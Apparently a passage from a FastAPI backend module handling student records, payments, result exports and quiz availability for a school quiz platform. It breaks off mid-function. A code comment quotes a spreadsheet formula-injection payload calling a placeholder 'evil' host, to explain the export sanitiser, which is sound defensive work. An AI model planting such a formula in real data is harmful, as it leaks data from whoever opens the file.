import asyncio
from datetime import datetime, timedelta
from typing import Optional
from uuid import uuid4
from fastapi import APIRouter, File, Form, HTTPException, Query, UploadFile
from fastapi.responses import StreamingResponse
from app.database.mongodb import db
from bson import ObjectId
from io import BytesIO, StringIO
import csv
import re
from app.models.user import UserCreate, StudentProfileUpdate, StudentQuizScheduleCreate
from app.models.organization import OrgStudentCreate, AdminSoloStudentCreate
from app.core.security import (
    get_current_admin,
    get_current_user,
    get_token_from_header_or_query,
    hash_password,
    viewer_is_admin,
)
from app.core.downloads import content_disposition, pdf_text, strip_sensitive
from app.core.storage import upload_file_to_storage
from app.core.schooling import (
    normalize_country,
    normalize_school_level,
    schooling_options,
    extract_level,
)
from app.services.scoring import is_correct_answer
from app.services.results_visibility import results_visible, redact_result
from app.services.quiz_schedule import parse_utc, utc_iso
from app.services.invoices import issue_invoice_and_notify
from fastapi import Depends
from reportlab.lib import colors
from reportlab.lib.pagesizes import letter, landscape
from reportlab.lib.styles import ParagraphStyle
from reportlab.platypus import Paragraph, SimpleDocTemplate, Spacer, Table, TableStyle
from openpyxl import Workbook

router = APIRouter(
    prefix="/students",
    tags=["Students"]
)

# Password hashes and one-time codes are never returned to a client, admin
# included (see app/core/downloads.py).
_strip_sensitive = strip_sensitive


async def require_self_or_admin(student_id: str, token: dict) -> dict:
    """Allow the account owner (a student token matching this id) or any
    admin token. Returns the student doc; raises 403/404 otherwise."""
    student = await db.users.find_one({"student_id": student_id, "role": "student"})
    if not student:
        raise HTTPException(status_code=404, detail="Student not found")
    if token.get("role") == "admin":
        return student
    if (
        token.get("role") == "student"
        and ObjectId.is_valid(token.get("user_id", ""))
        and str(student["_id"]) == token["user_id"]
    ):
        return student
    raise HTTPException(status_code=403, detail="You can only access your own account")


@router.get("/schooling-options")
async def get_schooling_options():
    return {
        "regions": schooling_options()
    }


def _count_correct_wrong(answers, questions):
    question_map = {
        q["id"]: q
        for q in questions
    }
    correct = 0
    wrong = 0

    for answer in answers:
        question = question_map.get(answer.get("question_id"))
        if not question:
            continue

        if is_correct_answer(answer, question):
            correct += 1
        else:
            wrong += 1

    return correct, wrong


async def _build_student_result_rows(student_id: str, is_admin: bool = True):
    results = []
    student = await db.users.find_one({"student_id": student_id})
    student_name = student.get("name") if student else None

    async for submission in db.submissions.find({"student_id": student_id}):
        quiz = await db.quizzes.find_one(
            {"_id": ObjectId(submission["quiz_id"])}
        )
        if not is_admin and not results_visible(quiz):
            continue  # results still hidden — omit from the student's export
        correct, wrong = _count_correct_wrong(
            submission.get("answers", []),
            quiz.get("questions", []) if quiz else []
        )
        results.append({
            "student_id": submission["student_id"],
            "student_name": student_name,
            # "quiz_id": submission["quiz_id"],
            "quiz_title": submission.get("quiz_title") or (quiz.get("title") if quiz else None),
            "score": submission.get("score", 0),
            "percentage": submission.get("percentage", 0),
            "time_taken": submission.get("time_taken", 0),
            "warnings": submission.get("warnings", 0),
            "rank": submission.get("rank"),
            # "correct_answers": correct,
            # "wrong_answers": wrong
        })

    return results


async def _build_quiz_result_rows(quiz_id: str):
    quiz = await db.quizzes.find_one({"_id": ObjectId(quiz_id)})
    if not quiz:
        raise HTTPException(status_code=404, detail="Quiz not found")

    results = []
    async for submission in db.submissions.find({"quiz_id": quiz_id}):
        student = await db.users.find_one({"student_id": submission["student_id"]})
        correct, wrong = _count_correct_wrong(
            submission.get("answers", []),
            quiz.get("questions", [])
        )
        results.append({
            "student_id": submission["student_id"],
            "student_name": student.get("name") if student else None,
            # "quiz_id": submission["quiz_id"],
            "quiz_title": quiz.get("title"),
            "score": submission.get("score", 0),
            "percentage": submission.get("percentage", 0),
            "time_taken": submission.get("time_taken", 0),
            "warnings": submission.get("warnings", 0),
            "rank": submission.get("rank"),
            # "correct_answers": correct,
            # "wrong_answers": wrong
        })

    return results


# Cell values that start with one of these are live formulas to Excel/Sheets
# when the file is opened — e.g. a student naming themselves
# =HYPERLINK("http://evil/steal?"&A1) turns a routine results export into
# code that runs in whichever admin opens it. Neutralise by prefixing a
# leading apostrophe, which every spreadsheet app renders as literal text
# instead of evaluating. Only touches values in exported files, not the name
# as stored or shown anywhere else in the app.
_FORMULA_PREFIXES = ("=", "+", "-", "@", "\t", "\r")


def _spreadsheet_safe(value):
    if isinstance(value, str) and value.startswith(_FORMULA_PREFIXES):
        return "'" + value
    return value


def _create_csv(rows):
    output = StringIO()
    writer = csv.writer(output)

    writer.writerow([
        "Student ID",
        "Student Name",
        "Quiz Title",
        "Score",
        "Percentage",
        "Time Taken",
        "Warnings",
        "Rank"
    ])

    for row in rows:
        writer.writerow([
            _spreadsheet_safe(row.get("student_id")),
            _spreadsheet_safe(row.get("student_name")),
            _spreadsheet_safe(row.get("quiz_title")),
            row.get("score"),
            row.get("percentage"),
            row.get("time_taken"),
            row.get("warnings"),
            row.get("rank")
        ])

    output.seek(0)
    return output.getvalue().encode("utf-8")


def _create_excel(rows):
    workbook = Workbook()
    sheet = workbook.active
    sheet.title = "Results"

    sheet.append([
        "Student ID",
        "Student Name",
        # "Quiz ID",
        "Quiz Title",
        "Score",
        "Percentage",
        "Time Taken",
        "Warnings",
        "Rank",
        # "Correct Answers",
        # "Wrong Answers"
    ])

    for row in rows:
        sheet.append([
            _spreadsheet_safe(row.get("student_id")),
            _spreadsheet_safe(row.get("student_name")),
            # row.get("quiz_id"),
            _spreadsheet_safe(row.get("quiz_title")),
            row.get("score"),
            row.get("percentage"),
            row.get("time_taken"),
            row.get("warnings"),
            row.get("rank"),
            # row.get("correct_answers"),
            # row.get("wrong_answers")
        ])

    sheet.column_dimensions['A'].width = 12
    sheet.column_dimensions['B'].width = 15
    sheet.column_dimensions['C'].width = 20
    sheet.column_dimensions['D'].width = 8
    sheet.column_dimensions['E'].width = 12
    sheet.column_dimensions['F'].width = 12
    sheet.column_dimensions['G'].width = 10
    sheet.column_dimensions['H'].width = 8

    buffer = BytesIO()
    workbook.save(buffer)
    buffer.seek(0)
    return buffer


def _create_pdf(rows, title="Student Results"):
    buffer = BytesIO()
    width, height = landscape(letter)
    doc = SimpleDocTemplate(
        buffer,
        pagesize=landscape(letter),
        leftMargin=40,
        rightMargin=40,
        topMargin=40,
        bottomMargin=40
    )

    columns = [
        "Student ID",
        "Student Name",
        # "Quiz ID",
        "Quiz Title",
        "Score",
        "Percentage",
        "Time",
        "Warnings",
        "Rank",
        # "Correct Answers",
        # "Wrong Answers"
    ]

    data = [columns]
    for row in rows:
        data.append([
            row.get("student_id", ""),
            row.get("student_name", ""),
            # row.get("quiz_id", ""),
            row.get("quiz_title", ""),
            row.get("score", ""),
            row.get("percentage", ""),
            row.get("time_taken", ""),
            row.get("warnings", ""),
            row.get("rank", ""),
            # row.get("correct_answers", ""),
            # row.get("wrong_answers", "")
        ])

    table = Table(
        data,
        colWidths=[55, 90, 60, 35, 60, 30, 45, 45, 35, 50, 50],
        repeatRows=1
    )
    style = TableStyle([
        ("BACKGROUND", (0, 0), (-1, 0), colors.lightgrey),
        ("TEXTCOLOR", (0, 0), (-1, 0), colors.black),
        ("ALIGN", (0, 0), (-1, -1), "LEFT"),
        ("FONTNAME", (0, 0), (-1, 0), "Helvetica-Bold"),
        ("FONTNAME", (0, 1), (-1, -1), "Helvetica"),
        ("FONTSIZE", (0, 0), (-1, -1), 8),
        ("GRID", (0, 0), (-1, -1), 0.2, colors.grey),
        ("VALIGN", (0, 0), (-1, -1), "TOP"),
    ])
    table.setStyle(style)

    story = [table]
    doc.build(story)

    buffer.seek(0)
    return buffer


def _create_certificate_pdf(student, quiz, submission):
    buffer = BytesIO()
    doc = SimpleDocTemplate(
        buffer,
        pagesize=letter,
        leftMargin=50,
        rightMargin=50,
        topMargin=50,
        bottomMargin=50
    )

    style_title = ParagraphStyle(
        name="Title",
        fontSize=28,
        leading=32,
        alignment=1,
        spaceAfter=24,
        textColor=colors.darkblue
    )
    style_subtitle = ParagraphStyle(
        name="Subtitle",
        fontSize=14,
        leading=18,
        alignment=1,
        textColor=colors.black
    )
    style_body = ParagraphStyle(
        name="Body",
        fontSize=12,
        leading=16,
        alignment=1,
        textColor=colors.black
    )
    style_details = ParagraphStyle(
        name="Details",
        fontSize=11,
        leading=14,
        alignment=1,
        textColor=colors.black
    )

    percentage = submission.get("percentage", 0)
    score = submission.get("score", 0)
    time_taken = submission.get("time_taken", 0)
    issued_on = datetime.utcnow().strftime("%B %d, %Y")

    story = [
        Paragraph("Certificate of Achievement", style_title),
        Spacer(1, 12),
        Paragraph(
            "This is to certify that", style_subtitle
        ),
        Spacer(1, 12),
        Paragraph(
            f"<b>{pdf_text(student.get('legal_name') or student.get('name') or 'Student')}</b>", style_title
        ),
        Spacer(1, 18),
        Paragraph(
            f"has successfully completed the quiz <b>{pdf_text(quiz.get('title', 'Quiz'))}</b>.",
            style_body
        ),
        Spacer(1, 18),
        Paragraph(
            "Details:", style_subtitle
        ),
        Spacer(1, 12),
        Paragraph(
            f"Score: <b>{score}</b> | Percentage: <b>{percentage}%</b> | Time Taken: <b>{time_taken} seconds</b>",
            style_details
        ),
        Spacer(1, 24),
        Paragraph(
            f"Issued on {issued_on}", style_details
        ),
        Spacer(1, 40),
        Paragraph(
            "______________________________", style_body
        ),
        Paragraph(
            "Authorized Signature", style_details
        )
    ]

    doc.build(story)
    buffer.seek(0)
    return buffer


# ──────────────────────────────────────────────────────────────────────────────
# ROUTES
# ──────────────────────────────────────────────────────────────────────────────

@router.get("/")
async def get_students(
    admin: dict = Depends(get_current_admin),
    skip: int = Query(0, ge=0),
    limit: int = Query(50, ge=1, le=200),
    search: Optional[str] = Query(None, description="matches name, email or student_id"),
    year_group: Optional[str] = Query(None),
    status: Optional[str] = Query(None, description="active | suspended"),
    student_type: Optional[str] = Query(None, description="solo | organization"),
    organization_id: Optional[str] = Query(None, description="restrict to one organization's students"),
):
    """
    Paginated student directory.

    Returns { items, total, active_count, skip, limit }. `total` and
    `active_count` reflect the current filter, not just the page.
    """
    query: dict = {"role": "student"}
    if year_group:
        query["year_group"] = year_group
    if status:
        query["status"] = status
    if student_type in ("solo", "organization"):
        query["student_type"] = student_type
    if organization_id:
        query["organization_id"] = organization_id
    if search and search.strip():
        rx = {"$regex": re.escape(search.strip()), "$options": "i"}
        query["$or"] = [{"name": rx}, {"legal_name": rx}, {"email": rx}, {"student_id": rx}]

    total = await db.users.count_documents(query)
    active_count = await db.users.count_documents({**query, "status": "active"})

    students = []
    student_ids = []
    cursor = db.users.find(query).sort("_id", -1).skip(skip).limit(limit)
    async for student in cursor:
        student["_id"] = str(student["_id"])
        _strip_sensitive(student)
        students.append(student)
        student_ids.append(student["student_id"])

    # Score aggregation for just this page of students
    scores_by_student = {}
    if student_ids:
        pipeline = [
            {"$match": {"student_id": {"$in": student_ids}}},
            {
                "$group": {
                    "_id": "$student_id",
                    "total_score": {"$sum": "$score"},
                    "total_submissions": {"$sum": 1},
                }
            },
        ]
        async for result in db.submissions.aggregate(pipeline):
            scores_by_student[result["_id"]] = result

    from app.services.student_accounts import official_name

    for student in students:
        # Staff always see the name captured at registration, not a display
        # name the student may have edited in their portal.
        student["name"] = official_name(student)
        stats = scores_by_student.get(student["student_id"])

        if stats:
            total_score = stats["total_score"]
            total_submissions = stats["total_submissions"]
            average_score = total_score / total_submissions if total_submissions > 0 else 0
        else:
            total_score = 0
            total_submissions = 0
            average_score = 0

        student["total_score"] = total_score
        student["average_score"] = round(average_score, 2)
        student["total_submissions"] = total_submissions

        # "Paid" means the student can actually sit quizzes:
        #  - solo: they bought their own annual access
        #  - organization: their school assigned them one of its licences
        if student.get("organization_id"):
            student["paid"] = student.get("licensed", True) is not False
        else:
            student["paid"] = student.get("subscription_status") == "active"

    return {
        "items": students,
        "total": total,
        "active_count": active_count,
        "skip": skip,
        "limit": limit,
    }


@router.get("/{student_id}")
async def get_student(student_id: str, token: dict = Depends(get_current_user)):
    student = await require_self_or_admin(student_id, token)

    from app.services.student_accounts import official_name
    student["_id"] = str(student["_id"])
    student["name"] = official_name(student)
    _strip_sensitive(student)

    submissions = []
    total_score = 0
    average_score = 0

    async for submission in db.submissions.find({"student_id": student_id}):
        total_score += submission.get("score", 0)
        submissions.append(submission)

    if len(submissions) > 0:
        average_score = total_score / len(submissions)

    student["total_score"] = total_score
    student["average_score"] = round(average_score, 2)
    student["total_submissions"] = len(submissions)

    return student


@router.delete("/{student_id}")
async def delete_student(student_id: str, admin: dict = Depends(get_current_admin)):
    student = await db.users.find_one({"student_id": student_id, "role": "student"})
    if not student:
        raise HTTPException(status_code=404, detail="Student not found")

    has_result = await db.submissions.find_one({"student_id": student_id})
    if has_result:
        raise HTTPException(
            status_code=409,
            detail=(
                "This student has quiz results and can no longer be deleted. "
                "You can suspend them instead."
            ),
        )

    await db.users.delete_one({"student_id": student_id, "role": "student"})
    await db.quiz_attempts.delete_many({"student_id": student_id})
    await db.groups.update_many({}, {"$pull": {"student_ids": student_id}})
    await db.quiz_assignments.update_many(
        {"target_type": "individual"},
        {"$pull": {"target_ids": student_id}},
    )

    return {"message": "Student deleted"}


@router.get("/organization/{org_id}")
async def get_org_students(org_id: str, admin: dict = Depends(get_current_admin)):

    students = []

    async for student in db.users.find(
        {
            "student_type": "organization",
            "organization_id": org_id
        }
    ):
        student["_id"] = str(student["_id"])
        students.append(_strip_sensitive(student))

    return students


@router.get("/year-group/{year_group}")
async def get_students_by_year_group(
    year_group: str,
    admin: dict = Depends(get_current_admin),
):

    students = []

    async for student in db.users.find(
        {
            "role": "student",
            "year_group": year_group
        }
    ):
        student["_id"] = str(student["_id"])
        students.append(_strip_sensitive(student))

    return students


@router.put("/suspend/{student_id}")
async def suspend_student(student_id: str, admin: dict = Depends(get_current_admin)):
    student = await db.users.find_one({"student_id": student_id, "role": "student"})
    if not student:
        raise HTTPException(status_code=404, detail="Student not found")

    await db.users.update_one(
        {"student_id": student_id, "role": "student"},
        {
            "$set": {
                "status": "suspended"
            }
        }
    )

    return {
        "message": "Student suspended"
    }


@router.put("/activate/{student_id}")
async def activate_student(student_id: str, admin: dict = Depends(get_current_admin)):
    student = await db.users.find_one({"student_id": student_id, "role": "student"})
    if not student:
        raise HTTPException(status_code=404, detail="Student not found")

    await db.users.update_one(
        {"student_id": student_id, "role": "student"},
        {
            "$set": {
                "status": "active"
            }
        }
    )

    return {
        "message": "Student activated"
    }


@router.put("/{student_id}/payment")
async def set_student_payment(
    student_id: str,
    paid: bool = Query(..., description="Must be false — revokes access. Granting access requires a receipt."),
    admin: dict = Depends(get_current_admin),
):
    """
    Admin manually revokes a SOLO student's Quest X access. Organization
    students are covered by their school's licences, not this.

    Granting access no longer happens here: it requires proof of the offline
    payment first, via POST /{student_id}/payment/receipt.
    """
    student = await db.users.find_one({"student_id": student_id, "role": "student"})
    if not student:
        raise HTTPException(status_code=404, detail="Student not found")
    if student.get("organization_id"):
        raise HTTPException(
            status_code=400,
            detail="This student belongs to an organization — manage their access from the school's licences.",
        )

    if paid:
        raise HTTPException(
            status_code=400,
            detail=(
                "A payment receipt is required to grant access. "
                "Upload one via POST /students/{student_id}/payment/receipt."
            ),
        )

    await db.users.update_one(
        {"student_id": student_id},
        {
            "$set": {"subscription_status": "inactive"},
            "$unset": {
                "subscription_source": "",
                "subscription_activated_at": "",
                "last_receipt_url": "",
                "last_receipt_id": "",
            },
        },
    )
    return {"message": "Access revoked.", "paid": False}


@router.post("/{student_id}/payment/receipt")
async def submit_payment_receipt(
    student_id: str,
    file: UploadFile = File(..., description="Photo or PDF of the payment receipt / transfer slip"),
    note: Optional[str] = Form(None, description="e.g. bank reference, cash collected by, etc."),
    amount: Optional[float] = Form(None, description="Amount paid, if known"),
    admin: dict = Depends(get_current_admin),
):
    """
    Admin uploads proof of an offline payment (bank transfer slip, cash
    receipt, etc.) for a SOLO student and, once it's stored, grants them
    Quest X access in the same step. This is the only way to grant manual
    access now — it keeps an auditable record of what was actually paid,
    instead of a bare status flip.
    """
    student = await db.users.find_one({"student_id": student_id, "role": "student"})
    if not student:
        raise HTTPException(status_code=404, detail="Student not found")
    if student.get("organization_id"):
        raise HTTPException(
            status_code=400,
            detail="This student belongs to an organization — manage their access from the school's licences.",
        )

    if not file.filename:
        raise HTTPException(status_code=400, detail="Receipt filename is required")

    content_type = file.content_type or ""
    if not (content_type.startswith("image/") or content_type == "application/pdf"):
        raise HTTPException(status_code=400, detail="Receipt must be an image or a PDF")

    file_bytes = await file.read()
    if not file_bytes:
        raise HTTPException(status_code=400, detail="Receipt file is empty")

    try:
        receipt_url = upload_file_to_storage(file_bytes, file.filename, content_type, folder="receipts")
    except RuntimeError as exc:
        raise HTTPException(status_code=500, detail=str(exc)) from exc

    now = datetime.utcnow()
    admin_identity = admin.get("email") or admin.get("id")

    payment_doc = {
        "payer_type": "student",
        "payer_id": str(student["_id"]),
        "student_id": student_id,
        "email": student.get("email"),
        "purchase_type": "manual_receipt",
        "status": "paid",
        "amount": amount,
        "currency": "USD",
        "note": note,
        "receipt_url": receipt_url,
        "uploaded_by": admin_identity,
        "created_at": now,
        "paid_at": now,
    }
    receipt = await db.payments.insert_one(payment_doc)
    payment_doc["_id"] = receipt.inserted_id

    await db.users.update_one(
        {"student_id": student_id},
        {"$set": {
            "subscription_status": "active",
            "subscription_activated_at": now,
            "subscription_source": "manual_admin",
            "subscription_activated_by": admin_identity,
            "last_receipt_url": receipt_url,
            "last_receipt_id": str(receipt.inserted_id),
        }},
    )

    # An invoice needs an amount — without one there is nothing to bill. The
    # portal makes the field required; an older client that omits it still
    # records the payment, just without an invoice.
    invoice = None
    if amount:
        invoice = await issue_invoice_and_notify(payment_doc)

    return {
        "message": (
            "Receipt recorded, access activated and the invoice emailed."
            if invoice else
            "Receipt recorded and access activated. No amount was given, so no invoice was issued."
        ),
        "paid": True,
        "receipt_url": receipt_url,
        "receipt_id": str(receipt.inserted_id),
        "invoice_number": (invoice or {}).get("invoice_number"),
    }


@router.get("/dashboard/{student_id}")
async def student_dashboard(student_id: str, token: dict = Depends(get_current_user)):
    student = await require_self_or_admin(student_id, token)

    quizzes = await db.quizzes.count_documents({})

    submissions = await db.submissions.count_documents(
        {"student_id": student_id}
    )

    return {
        "student_name": student.get("name"),
        "student_type": student.get("student_type", "solo"),
        "quizzes_attempted": submissions,
        "available_quizzes": quizzes,
        "status": student.get("status", "active")
    }


@router.get("/results/{student_id}")
async def student_results(student_id: str, token: dict = Depends(get_current_user)):
    await require_self_or_admin(student_id, token)
    is_admin = token.get("role") == "admin"

    results = []
    quiz_cache: dict = {}

    async for submission in db.submissions.find(
        {"student_id": student_id}
    ):
        submission["_id"] = str(submission["_id"])
        qid = submission["quiz_id"]
        if qid not in quiz_cache:
            quiz_cache[qid] = await db.quizzes.find_one({"_id": ObjectId(qid)})
        quiz = quiz_cache[qid]
        # Prefer the title captured at submission time — it survives the quiz
        # later being deleted. Only fall back to a live lookup for older
        # submissions recorded before that was captured.
        submission["quiz_title"] = submission.get("quiz_title") or (quiz.get("title") if quiz else None)
        if not is_admin:
            redact_result(submission, quiz)
        results.append(submission)

    return results


@router.get("/results/{student_id}/export")
async def export_student_results(
    student_id: str,
    format: str = "csv",
    token: dict = Depends(get_current_user),
):
    student = await require_self_or_admin(student_id, token)
    is_admin = token.get("role") == "admin"

    rows = await _build_student_result_rows(student_id, is_admin=is_admin)
    if not rows:
        raise HTTPException(
            status_code=404,
            detail="No results found for this student"
        )

    filename = f"{student_id}_results.{'xlsx' if format == 'excel' else format}"

    if format == "csv":
        payload = _create_csv(rows)
        return StreamingResponse(
            BytesIO(payload),
            media_type="text/csv",
            headers={
                "Content-Disposition": content_disposition(filename)
            }
        )

    if format == "excel":
        payload = _create_excel(rows)
        return StreamingResponse(
            payload,
            media_type=(
                "application/vnd.openxmlformats-officedocument"
                ".spreadsheetml.sheet"
            ),
            headers={
                "Content-Disposition": content_disposition(filename)
            }
        )

    if format == "pdf":
        payload = _create_pdf(rows, title=f"Results for {student['name']}")
        return StreamingResponse(
            payload,
            media_type="application/pdf",
            headers={
                "Content-Disposition": content_disposition(filename)
            }
        )

    raise HTTPException(
        status_code=400,
        detail="Invalid export format. Use csv, excel, or pdf"
    )


@router.get("/{student_id}/certificate/{quiz_id}")
async def generate_certificate(
    student_id: str,
    quiz_id: str,
    # Reached via a plain <a href>/<iframe src> in the portal, which can't
    # attach an Authorization header — accepts the token via ?token= too.
    token: dict = Depends(get_token_from_header_or_query),
):
    student = await require_self_or_admin(student_id, token)
    is_admin = token.get("role") == "admin"

    if not ObjectId.is_valid(quiz_id):
        raise HTTPException(
            status_code=400,
            detail="Invalid Quiz ID format"
        )

    quiz = await db.quizzes.find_one({"_id": ObjectId(quiz_id)})
    if not quiz:
        raise HTTPException(
            status_code=404,
            detail="Quiz not found"
        )

    if not is_admin and not results_visible(quiz):
        raise HTTPException(
            status_code=403,
            detail="Results for this quiz have not been released yet."
        )

    submission = await db.submissions.find_one(
        {
            "student_id": student_id,
            "quiz_id": quiz_id
        }
    )
    if not submission:
        raise HTTPException(
            status_code=404,
            detail="No submission found for this student and quiz"
        )

    payload = _create_certificate_pdf(student, quiz, submission)
    filename = f"{student_id}_{quiz.get('title', 'certificate').replace(' ', '_')}_certificate.pdf"

    return StreamingResponse(
        payload,
        media_type="application/pdf",
        headers={
            "Content-Disposition": content_disposition(filename)
        }
    )


@router.get("/quiz-results/{quiz_id}/export")
async def export_quiz_results(
    quiz_id: str,
    format: str = "csv",
    admin: dict = Depends(get_current_admin),
):
    rows = await _build_quiz_result_rows(quiz_id)
    if not rows:
        raise HTTPException(
            status_code=404,
            detail="No results found for this quiz"
        )

    filename = f"{quiz_id}_results.{'xlsx' if format == 'excel' else format}"

    if format == "csv":
        payload = _create_csv(rows)
        return StreamingResponse(
            BytesIO(payload),
            media_type="text/csv",
            headers={
                "Content-Disposition": content_disposition(filename)
            }
        )

    if format == "excel":
        payload = _create_excel(rows)
        return StreamingResponse(
            payload,
            media_type=(
                "application/vnd.openxmlformats-officedocument"
                ".spreadsheetml.sheet"
            ),
            headers={
                "Content-Disposition": content_disposition(filename)
            }
        )

    if format == "pdf":
        payload = _create_pdf(rows, title=f"Quiz Results for {quiz_id}")
        return StreamingResponse(
            payload,
            media_type="application/pdf",
            headers={
                "Content-Disposition": content_disposition(filename)
            }
        )

    raise HTTPException(
        status_code=400,
        detail="Invalid export format. Use csv, excel, or pdf"
    )


@router.get("/notifications/{student_id}")
async def notifications(student_id: str, token: dict = Depends(get_current_user)):
    await require_self_or_admin(student_id, token)

    notifications = []

    async for item in db.notifications.find(
        {"student_id": student_id}
    ):
        item["_id"] = str(item["_id"])
        notifications.append(item)

    return notifications


@router.put("/{student_id}/year-group")
async def update_year_group(
    student_id: str,
    year_group: str,
    admin: dict = Depends(get_current_admin),
):
    # Admin-only: a student moving themselves between levels would reach
    # another level's quizzes. Students ask their school / support instead.
    student = await db.users.find_one({"student_id": student_id, "role": "student"})
    if not student:
        raise HTTPException(status_code=404, detail="Student not found")

    try:
        year_group = normalize_school_level(student.get("country"), year_group)
    except ValueError as e:
        raise HTTPException(
            status_code=400,
            detail=str(e)
        )

    await db.users.update_one(
        {"student_id": student_id},
        {
            "$set": {
                "year_group": year_group
            }
        }
    )

    return {
        "message": "Year group updated"
    }


@router.get("/{student_id}/dashboard")
async def dashboard(student_id: str, token: dict = Depends(get_current_user)):
    student = await require_self_or_admin(student_id, token)

    year_group = student.get("year_group")
    org_id = student.get("organization_id")
    user_id = str(student.get("_id"))

    level = student.get("level") or extract_level(year_group)
    session_name = student.get("session")

    or_conds = [{"target_type": "everyone"}]
    if year_group:
        or_conds.append({"target_type": "year_group", "target_ids": {"$in": [year_group]}})
    if level and not org_id:
        # Level-based auto-assignment is solo-only. Organization students only
        # gain access once their org is explicitly assigned (below), and even
        # then only if their own level matches the quiz's level.
        or_conds.append({
            "target_type": "level",
            "target_ids": {"$in": [level]},
            # A level assignment created with a session_filter only reaches
            # solo students who registered under that exact session.
            "session_filter": {"$in": [None, session_name]},
        })
    if session_name:
        or_conds.append({"target_type": "session", "target_ids": {"$in": [session_name]}})
    if org_id:
        or_conds.append({"target_type": "organization", "target_ids": {"$in": [org_id]}})
    if student_id or user_id:
        or_conds.append({"target_type": "individual", "target_ids": {"$in": [student_id, user_id]}})

    group_ids = [
        str(gid)
        for gid in await db.groups.distinct(
            "_id", {"student_ids": {"$in": [student_id, user_id]}}
        )
    ]
    if group_ids:
        or_conds.append({"target_type": "group", "target_ids": {"$in": group_ids}})

    assignments = await db.quiz_assignments.find(
        {"$or": or_conds}, {"quiz_id": 1, "target_type": 1}
    ).to_list(length=None)
    org_gated_quiz_ids = {a["quiz_id"] for a in assignments if a.get("target_type") == "organization"}
    matching_quiz_ids = {a["quiz_id"] for a in assignments if a.get("target_type") != "organization"}

    if org_gated_quiz_ids:
        # An organization-target assignment reaches this student only once the
        # organization has scheduled a start window for the quiz (the admin
        # assigns → the org is notified → the org schedules → students see it),
        # and only if the quiz's own level matches theirs.
        from app.services.quiz_schedule import org_scheduled_quiz_ids
        released = await org_scheduled_quiz_ids(org_id)
        org_gated_oids = [ObjectId(qid) for qid in org_gated_quiz_ids if ObjectId.is_valid(qid)]
        async for q in db.quizzes.find({"_id": {"$in": org_gated_oids}}, {"level": 1}):
            qid = str(q["_id"])
            if qid not in released:
                continue
            if not q.get("level") or q.get("level") == level:
                matching_quiz_ids.add(qid)

    matching_quiz_ids = list(matching_quiz_ids)

    submitted_quiz_ids = set(await db.submissions.distinct(
        "quiz_id",
        {"student_id": student_id, "quiz_id": {"$in": matching_quiz_ids}},
    ))

    quiz_object_ids = []
    for q_id in matching_quiz_ids:
        try:
            quiz_object_ids.append(ObjectId(q_id))
        except:
            pass

    available_quizzes = await db.quizzes.count_documents(
        {"_id": {"$in": quiz_object_ids}}
    )

    attempted = await db.submissions.count_documents(
        {"student_id": student_id}
    )

    subscription_status = student.get("subscription_status", "inactive")
    # Who may actually open a quiz:
    #  - org students: their school assigned them a licence
    #  - solo students: they bought their own annual access
    if org_id:
        can_take_quizzes = student.get("licensed", True) is not False
    else:
        can_take_quizzes = subscription_status == "active"
    # Same account rule the quiz start enforces, so the dashboard never offers
    # a quiz the student will be refused at the last screen.
    from app.services.quiz_schedule import account_blocked
    if account_blocked(student):
        can_take_quizzes = False

    return {
        "student_name": student.get("name"),
        "student_type": student.get("student_type", "solo"),
        "year_group": year_group,
        "level": level,
        "available_quizzes": available_quizzes,
        "quizzes_attempted": attempted,
        "status": student.get("status", "active"),
        "subscription_status": subscription_status,
        "can_take_quizzes": can_take_quizzes,
        # Org students need a licence from their school to open quizzes.
        "licensed": (
            student.get("licensed", True) is not False
            or not student.get("organization_id")
        ),
    }


@router.get("/available-quizzes/{student_id}")
async def available_quizzes(student_id: str, token: dict = Depends(get_current_user)):
    student = await require_self_or_admin(student_id, token)

    year_group = student.get("year_group")
    org_id = student.get("organization_id")
    user_id = str(student.get("_id"))

    level = student.get("level") or extract_level(year_group)
    session_name = student.get("session")

    or_conds = [{"target_type": "everyone"}]
    if year_group:
        or_conds.append({"target_type": "year_group", "target_ids": {"$in": [year_group]}})
    if level and not org_id:
        # Level-based auto-assignment is solo-only. Organization students only
        # gain access once their org is explicitly assigned (below), and even
        # then only if their own level matches the quiz's level.
        or_conds.append({
            "target_type": "level",
            "target_ids": {"$in": [level]},
            # A level assignment created with a session_filter only reaches
            # solo students who registered under that exact session.
            "session_filter": {"$in": [None, session_name]},
        })
    if session_name:
        or_conds.append({"target_type": "session", "target_ids": {"$in": [session_name]}})
    if org_id:
        or_conds.append({"target_type": "organization", "target_ids": {"$in": [org_id]}})
    if student_id or user_id:
        or_conds.append({"target_type": "individual", "target_ids": {"$in": [student_id, user_id]}})

    group_ids = [
        str(gid)
        for gid in await db.groups.distinct(
            "_id", {"student_ids": {"$in": [student_id, user_id]}}
        )
    ]
    if group_ids:
        or_conds.append({"target_type": "group", "target_ids": {"$in": group_ids}})

    assignments = await db.quiz_assignments.find(
        {"$or": or_conds}, {"quiz_id": 1, "target_type": 1}
    ).to_list(length=None)
    org_gated_quiz_ids = {a["quiz_id"] for a in assignments if a.get("target_type") == "organization"}
    matching_quiz_ids = {a["quiz_id"] for a in assignments if a.get("target_type") != "organization"}

    if org_gated_quiz_ids:
        # An organization-target assignment reaches this student only once the
        # organization has scheduled a start window for the quiz (the admin
        # assigns → the org is notified → the org schedules → students see it),
        # and only if the quiz's own level matches theirs.
        from app.services.quiz_schedule import org_scheduled_quiz_ids
        released = await org_scheduled_quiz_ids(org_id)
        org_gated_oids = [ObjectId(qid) for qid in org_gated_quiz_ids if ObjectId.is_valid(qid)]
        async for q in db.quizzes.find({"_id": {"$in": org_gated_oids}}, {"level": 1}):
            qid = str(q["_id"])
            if qid not in released:
                continue
            if not q.get("level") or q.get("level") == level:
                matching_quiz_ids.add(qid)

    matching_quiz_ids = list(matching_quiz_ids)

    submitted_quiz_ids = set(await db.submissions.distinct(
        "quiz_id",
        {"student_id": student_id, "quiz_id": {"$in": matching_quiz_ids}},
    ))

    quiz_object_ids = []
    for q_id in matching_quiz_ids:
        try:
            quiz_object_ids.append(ObjectId(q_id))
        except:
            pass

    from app.services.quiz_schedule import (
        org_windows_for_org,
        overlay_window,
        student_windows_for_student,
        overlay_student_window,
    )
    org_windows = await org_windows_for_org(org_id) if org_id else {}
    # Solo students can book their own start time per quiz.
    student_windows = {} if org_id else await student_windows_for_student(student_id)

    quizzes = []
    async for quiz in db.quizzes.find(
        {"_id": {"$in": quiz_object_ids}}
    ).sort("_id", -1):
        quiz["_id"] = str(quiz["_id"])
        quiz["submitted"] = quiz["_id"] in submitted_quiz_ids
        quiz = overlay_window(quiz, org_windows.get(quiz["_id"]))
        sched = student_windows.get(quiz["_id"])
